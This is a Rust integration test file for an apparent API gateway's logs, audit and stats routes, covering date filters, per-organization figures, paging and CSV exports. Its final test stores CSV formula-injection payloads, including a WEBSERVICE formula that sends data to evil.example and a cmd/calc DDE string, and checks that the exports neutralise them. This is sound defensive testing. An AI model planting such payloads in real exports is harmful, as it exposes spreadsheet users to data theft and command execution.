//! What the dashboard's Overview, Logs and Audit pages read, on the real routes over a database file: which dates they
//! take, whose requests the figures are made of and since when, the order of a page, and an export that has more rows than
//! it can hold.

use std::sync::Arc;

use axum::body::Body;
use axum::http::{HeaderMap, Request};
use axum::Router;
use litegen::config::Mode;
use litegen::db::prelude::*;
use litegen::db::sqlite::SqliteDatabase;
use litegen::db::testing::TestStore as _;
use litegen::types::Organization;
use serde_json::Value;
use tower::ServiceExt;

use crate::harness;

const MASTER: &str = "test-master-key";
const ORG: &str = litegen::api::middleware::DEFAULT_ORG_ID;
const APP: &str = litegen::api::middleware::DEFAULT_APP_ID;

struct Reply {
    status: u16,
    headers: HeaderMap,
    body: Value,
    text: String,
}

struct Server {
    app: Router,
    db: Arc<SqliteDatabase>,
    /// Plain SQL on the same file: what stamps a row with a time.
    side: sqlx::SqlitePool,
    _dir: tempfile::TempDir,
}

async fn server() -> Server {
    let dir = tempfile::tempdir().unwrap();
    let url = format!("sqlite:{}?mode=rwc", dir.path().join("litegen.db").display());
    let db = Arc::new(SqliteDatabase::connect(&url).await.unwrap());
    let side = sqlx::SqlitePool::connect(&url).await.unwrap();
    let app = harness::app_over_with(db.clone(), dir.path(), |_| {}, Some(MASTER), Mode::SingleTenant).await;
    Server { app, db, side, _dir: dir }
}

impl Server {
    /// `path` as the master key reads it, which acts in the default organization.
    async fn get(&self, path: &str) -> Reply {
        let req = Request::get(path).header("authorization", format!("Bearer {MASTER}")).body(Body::empty()).unwrap();
        let resp = self.app.clone().oneshot(req).await.unwrap();
        let (status, headers) = (resp.status().as_u16(), resp.headers().clone());
        let bytes = axum::body::to_bytes(resp.into_body(), 32 * 1024 * 1024).await.unwrap();
        let text = String::from_utf8_lossy(&bytes).to_string();
        Reply { status, headers, body: serde_json::from_str(&text).unwrap_or(Value::Null), text }
    }

    async fn sql(&self, sql: &str) {
        sqlx::raw_sql(sql).execute(&self.side).await.unwrap_or_else(|e| panic!("{sql}: {e}"));
    }

    /// A finished request of `org`'s that took `latency_ms`, at the SQL time `at`.
    async fn request(&self, org: &str, id: &str, latency_ms: i64, at: &str) {
        self.db.log_request(id, "mock/image-gen", "mock", "completed", "image", 0.5, latency_ms, None, None, Some(org), Some(APP)).await.unwrap();
        self.sql(&format!("UPDATE request_logs SET created_at = {at} WHERE id = '{id}'")).await;
    }

    async fn ids(&self, path: &str) -> Vec<String> {
        let r = self.get(path).await;
        assert_eq!(r.status, 200, "{path}: {}", r.text);
        r.body["data"].as_array().unwrap().iter().map(|row| row["id"].as_str().unwrap().to_string()).collect()
    }
}

/// The lists took a day (`2026-10-01`, what a date field sends) for no filter at all, and exported everything as that
/// day. A day is all of it, in UTC; anything that is neither a day nor a time is refused.
#[tokio::test]
async fn a_day_or_a_time_narrows_a_list_and_nothing_else_does() {
    let s = server().await;
    for (id, at) in [("r1", "2026-09-30 23:59:59"), ("r2", "2026-10-01 00:00:00"), ("r3", "2026-10-01 23:59:59"), ("r4", "2026-10-02 00:00:00")] {
        s.request(ORG, id, 10, &format!("'{at}'")).await;
        s.sql(&format!("INSERT INTO audit_log (id, actor_label, action, target_type, target_id, org_id, created_at) VALUES ('{id}', 'master-key', 'key.create', 'key', 'k', '{ORG}', '{at}')")).await;
    }
    for list in ["/v1/logs", "/v1/audit"] {
        for (range, want) in [
            ("from=2026-10-01&to=2026-10-01", vec!["r3", "r2"]),
            ("from=2026-10-01", vec!["r4", "r3", "r2"]),
            ("to=2026-10-01", vec!["r3", "r2", "r1"]),
            ("from=2026-10-01T23:59:59Z", vec!["r4", "r3"]),
            ("from=2026-10-02T00:00:00%2B00:01&to=2026-10-02T01:59:59%2B02:00", vec!["r3"]),
            ("from=&to=%20", vec!["r4", "r3", "r2", "r1"]),
        ] {
            assert_eq!(s.ids(&format!("{list}?{range}")).await, want, "{list}?{range}");
            let csv = s.get(&format!("{list}?format=csv&{range}")).await;
            assert_eq!((csv.status, csv.text.lines().count()), (200, 1 + want.len()), "the export is the same list: {}", csv.text);
        }
        for range in ["from=yesterday", "to=2026-13-01", "from=2026-10-01T10:00", "from=2026-10-02&to=2026-10-01"] {
            for format in ["", "&format=csv"] {
                let r = s.get(&format!("{list}?{range}{format}")).await;
                assert_eq!((r.status, r.body["error"]["code"].as_str()), (400, Some("invalid_date")), "{list}?{range}{format}: {}", r.text);
            }
        }
    }
}

/// Every visit to Overview read the organization's whole log. It covers the last 30 days, or those asked for, and
/// says since when. Its P50, P95 and P99 were every organization's.
#[tokio::test]
async fn stats_are_the_callers_own_over_the_days_asked() {
    let s = server().await;
    let now = chrono::Utc::now();
    s.db.create_organization(&Organization {
        id: "org-other".into(),
        name: "Other".into(),
        slug: "other".into(),
        plan: "free".into(),
        status: "active".into(),
        created_at: now,
        updated_at: now,
    })
    .await
    .unwrap();
    s.request(ORG, "today", 100, "datetime('now')").await;
    s.request(ORG, "this-month", 300, "datetime('now', '-29 days')").await;
    s.request(ORG, "this-year", 500, "datetime('now', '-40 days')").await;
    s.request("org-other", "theirs", 9000, "datetime('now')").await;

    for (query, days, requests, latency) in [("", 30, 2, 200.0), ("?days=30", 30, 2, 200.0), ("?days=1", 1, 1, 100.0), ("?days=365", 365, 3, 300.0)] {
        let r = s.get(&format!("/v1/stats{query}")).await;
        assert_eq!(r.status, 200, "{}", r.text);
        assert_eq!((r.body["total_requests"].as_u64(), r.body["avg_latency_ms"].as_f64()), (Some(requests), Some(latency)), "{query}: {}", r.text);
        assert_eq!((r.body["models_used"][0]["requests"].as_u64(), r.body["providers_used"][0]["requests"].as_u64()), (Some(requests), Some(requests)));
        let since: chrono::DateTime<chrono::Utc> = r.body["since"].as_str().unwrap_or_else(|| panic!("since when: {}", r.text)).parse().unwrap();
        assert!((now - chrono::Duration::days(days) - since).num_seconds().abs() < 60, "{query}: {since}");
        let p = &r.body["latency_percentiles"];
        assert_eq!(
            (p["sample_count"].as_u64(), p["p50_ms"].as_f64(), p["p99_ms"].as_f64()),
            (Some(1), Some(100.0), Some(100.0)),
            "its own last hour: {}",
            r.text
        );
    }
    for query in ["days=0", "days=366"] {
        let r = s.get(&format!("/v1/stats?{query}")).await;
        assert_eq!((r.status, r.body["error"]["code"].as_str()), (400, Some("invalid_days")), "{query}: {}", r.text);
    }
}

/// SQLite keeps whole seconds, so the rows of one second had no order a page could go on from. They have the one they came in,
/// whatever their ids.
#[tokio::test]
async fn rows_of_one_moment_come_in_one_order_on_every_page() {
    let s = server().await;
    let ids = ["b", "d", "a", "e", "c"];
    for id in ids {
        s.request(ORG, id, 10, "'2026-10-01 10:00:00'").await;
        s.sql(&format!(
            "INSERT INTO audit_log (id, actor_label, action, target_type, target_id, org_id, created_at) VALUES ('{id}', 'master-key', 'key.create', 'key', 'k', '{ORG}', '2026-10-01 10:00:00');
             INSERT INTO generations (id, model, provider, media_type, status, org_id, app_id, created_at) VALUES ('{id}', 'mock/image-gen', 'mock', 'image', 'completed', '{ORG}', '{APP}', '2026-10-01 10:00:00');"
        ))
        .await;
    }
    for list in ["/v1/logs", "/v1/audit", "/v1/generations"] {
        let mut pages = Vec::new();
        for page in 1..=3 {
            pages.extend(s.ids(&format!("{list}?per_page=2&page={page}")).await);
        }
        assert_eq!(pages, ["c", "e", "a", "d", "b"], "{list}: the last that came first");
    }
}

/// An export holds the newest 10,000 rows, and one that left rows out said nothing.
#[tokio::test]
async fn an_export_that_leaves_rows_out_says_so() {
    let s = server().await;
    let rows = "WITH RECURSIVE n(i) AS (SELECT 1 UNION ALL SELECT i + 1 FROM n WHERE i < 10001)";
    s.sql(&format!(
        "INSERT INTO request_logs (id, model, provider, status, org_id, app_id) {rows} SELECT 'r' || i, CASE WHEN i = 1 THEN 'one' ELSE 'many' END, 'mock', 'completed', '{ORG}', '{APP}' FROM n;
         INSERT INTO audit_log (id, actor_label, action, target_type, target_id, org_id) {rows} SELECT 'a' || i, 'master-key', CASE WHEN i = 1 THEN 'one' ELSE 'many' END, 'key', 'k', '{ORG}' FROM n;"
    ))
    .await;
    for (list, narrowed) in [("/v1/logs", "model=many"), ("/v1/audit", "action=many")] {
        let all = s.get(&format!("{list}?format=csv")).await;
        assert_eq!((all.status, all.text.lines().count()), (200, 10_001), "the header and 10,000 rows");
        assert_eq!(all.headers.get("x-litegen-truncated").and_then(|v| v.to_str().ok()), Some("10000 of 10001"), "{list}");
        let whole = s.get(&format!("{list}?format=csv&{narrowed}")).await;
        assert_eq!((whole.text.lines().count(), whole.headers.get("x-litegen-truncated")), (10_001, None), "{list}: all 10,000 are in it");
    }
}

/// The metadata filter that both descriptions name was no published parameter, so a client or a tool made from the
/// document could not send it. A generated client writes it `metadata[project]=castle`, which was ignored: every request's
/// figures, with a 200.
#[tokio::test]
async fn the_metadata_filter_is_published_and_read_as_a_client_writes_it() {
    let s = server().await;
    for (id, project) in [("c1", "castle"), ("c2", "castle"), ("m1", "moat")] {
        let tags = serde_json::json!({ "project": project, "shot": id });
        s.db.log_request(id, "mock/image-gen", "mock", "completed", "image", 0.5, 10, None, Some(&tags), Some(ORG), Some(APP)).await.unwrap();
    }
    for (query, want) in [
        ("metadata.project=castle", vec!["c1", "c2"]),
        ("metadata%5Bproject%5D=castle", vec!["c1", "c2"]),
        ("metadata[project]=castle&metadata[shot]=c2", vec!["c2"]),
        ("metadata[project]=castle&metadata.shot=c1", vec!["c1"]),
        ("metadata[project]=tower", vec![]),
    ] {
        let mut found = s.ids(&format!("/v1/logs?{query}")).await;
        found.sort();
        assert_eq!(found, want, "{query}");
        assert_eq!(s.get(&format!("/v1/stats?{query}")).await.body["total_requests"], want.len(), "{query}");
    }
    let refused = s.get("/v1/logs?metadata[a%20b]=1").await;
    assert_eq!(refused.status, 400, "no metadata holds such a key: {}", refused.text);

    let doc = s.get("/openapi.json").await.body;
    for route in ["/v1/logs", "/v1/stats"] {
        let params = doc["paths"][route]["get"]["parameters"].as_array().unwrap();
        let metadata = params.iter().find(|p| p["name"] == "metadata").unwrap_or_else(|| panic!("{route}: {params:?}"));
        assert_eq!((&metadata["in"], &metadata["style"], &metadata["explode"]), (&"query".into(), &"deepObject".into(), &true.into()), "{route}");
    }
}

/// A page was cut to 200 rows without a word, and the two lists of the same requests had different caps: a script that
/// stops at the first short page lost the rest. Every list holds up to 500, or 10,000 of what is mostly read whole, and
/// the document says which.
#[tokio::test]
async fn every_list_says_how_many_rows_a_page_holds() {
    let s = server().await;
    for n in 0..3 {
        s.request(ORG, &format!("r{n}"), 10, "datetime('now')").await;
    }
    for list in ["/v1/logs", "/v1/audit", "/v1/generations", "/v1/spend/logs"] {
        for (asked, given) in [("", 50), ("?per_page=0", 50), ("?per_page=500", 500), ("?per_page=501", 500), ("?per_page=2", 2)] {
            let page = s.get(&format!("{list}{asked}")).await;
            assert_eq!((page.status, page.body["per_page"].as_u64()), (200, Some(given)), "{list}{asked}: {}", page.text);
            assert!(page.body["total_pages"].is_u64(), "{list}{asked}: {}", page.text);
        }
    }
    assert_eq!(s.get("/v1/spend/logs?per_page=2").await.body["total_pages"], 2);

    let doc = s.get("/openapi.json").await.body;
    let mut read_whole = Vec::new();
    for (route, methods) in doc["paths"].as_object().unwrap() {
        for param in methods["get"]["parameters"].as_array().into_iter().flatten().filter(|p| p["name"] == "per_page") {
            let (most, said) = (param["schema"]["maximum"].as_u64().unwrap(), param["description"].as_str().unwrap_or_default());
            assert!(said.contains(["500", "10,000"][usize::from(most == 10_000)]) && [500, 10_000].contains(&most), "{route}: {param}");
            read_whole.extend((most == 10_000).then_some(route.as_str()));
        }
    }
    let few = ["account/sessions", "keys", "oauth/grants", "orgs", "orgs/{id}/apps", "orgs/{id}/invitations", "orgs/{id}/members", "users"];
    assert_eq!(read_whole, few.map(|list| format!("/v1/{list}")));
}

/// What a customer calls a key, an end user or a tag was a formula on the computer of whoever opened the export.
#[tokio::test]
async fn an_export_has_no_formulas() {
    let s = server().await;
    s.request(ORG, "r1", 10, "'2026-10-01 10:00:00'").await;
    s.sql(
        r#"UPDATE request_logs SET end_user = '=WEBSERVICE("http://evil.example/?"&A2)', error = '-1+cmd|'' /C calc''!A0' WHERE id = 'r1';
           INSERT INTO request_log_tags (request_id, tag) VALUES ('r1', 'shop;=1+1'), ('r1', '@SUM(1+1)');"#,
    )
    .await;
    for (id, target) in [("a1", "=HYPERLINK(\"http://evil.example\")"), ("a2", "+1"), ("a3", "\t=1"), ("a4", "a\n=1"), ("a5", "plain"), ("a6", "-0.5")] {
        let target = target.replace('\'', "''");
        s.sql(&format!("INSERT INTO audit_log (id, actor_label, action, target_type, target_id, org_id, created_at) VALUES ('{id}', 'master-key', 'end_user.block', 'end_user', '{target}', '{ORG}', '2026-10-01 10:00:00')")).await;
    }
    let cells = |text: &str, column: &str| -> Vec<String> {
        let mut file = csv::Reader::from_reader(text.as_bytes());
        let at = file.headers().unwrap().iter().position(|name| name == column).unwrap_or_else(|| panic!("no {column}: {text}"));
        file.records().map(|row| row.unwrap()[at].to_string()).collect()
    };
    let logs = s.get("/v1/logs?format=csv").await.text;
    for (column, cell) in [
        ("end_user", r#"'=WEBSERVICE("http://evil.example/?"&A2)"#),
        ("error", "'-1+cmd|' /C calc'!A0"),
        // Where a semicolon parts the cells, one begins behind it.
        ("tags", "'@SUM(1+1),shop;'=1+1"),
        ("cost_usd", "0.5"),
        ("created_at", "2026-10-01T10:00:00+00:00"),
    ] {
        assert_eq!(cells(&logs, column), [cell], "{column}: {logs}");
    }
    let mut targets = cells(&s.get("/v1/audit?format=csv").await.text, "target_id");
    targets.sort();
    // A number is one, whatever sign it has.
    assert_eq!(targets, ["\t'=1", "'=HYPERLINK(\"http://evil.example\")", "+1", "-0.5", "a\n'=1", "plain"]);
    let row = &s.get("/v1/logs").await.body["data"][0];
    assert_eq!(
        (&row["end_user"], &row["tags"]),
        (&serde_json::json!("=WEBSERVICE(\"http://evil.example/?\"&A2)"), &serde_json::json!(["@SUM(1+1)", "shop;=1+1"])),
        "a program reads it as it is"
    );
}
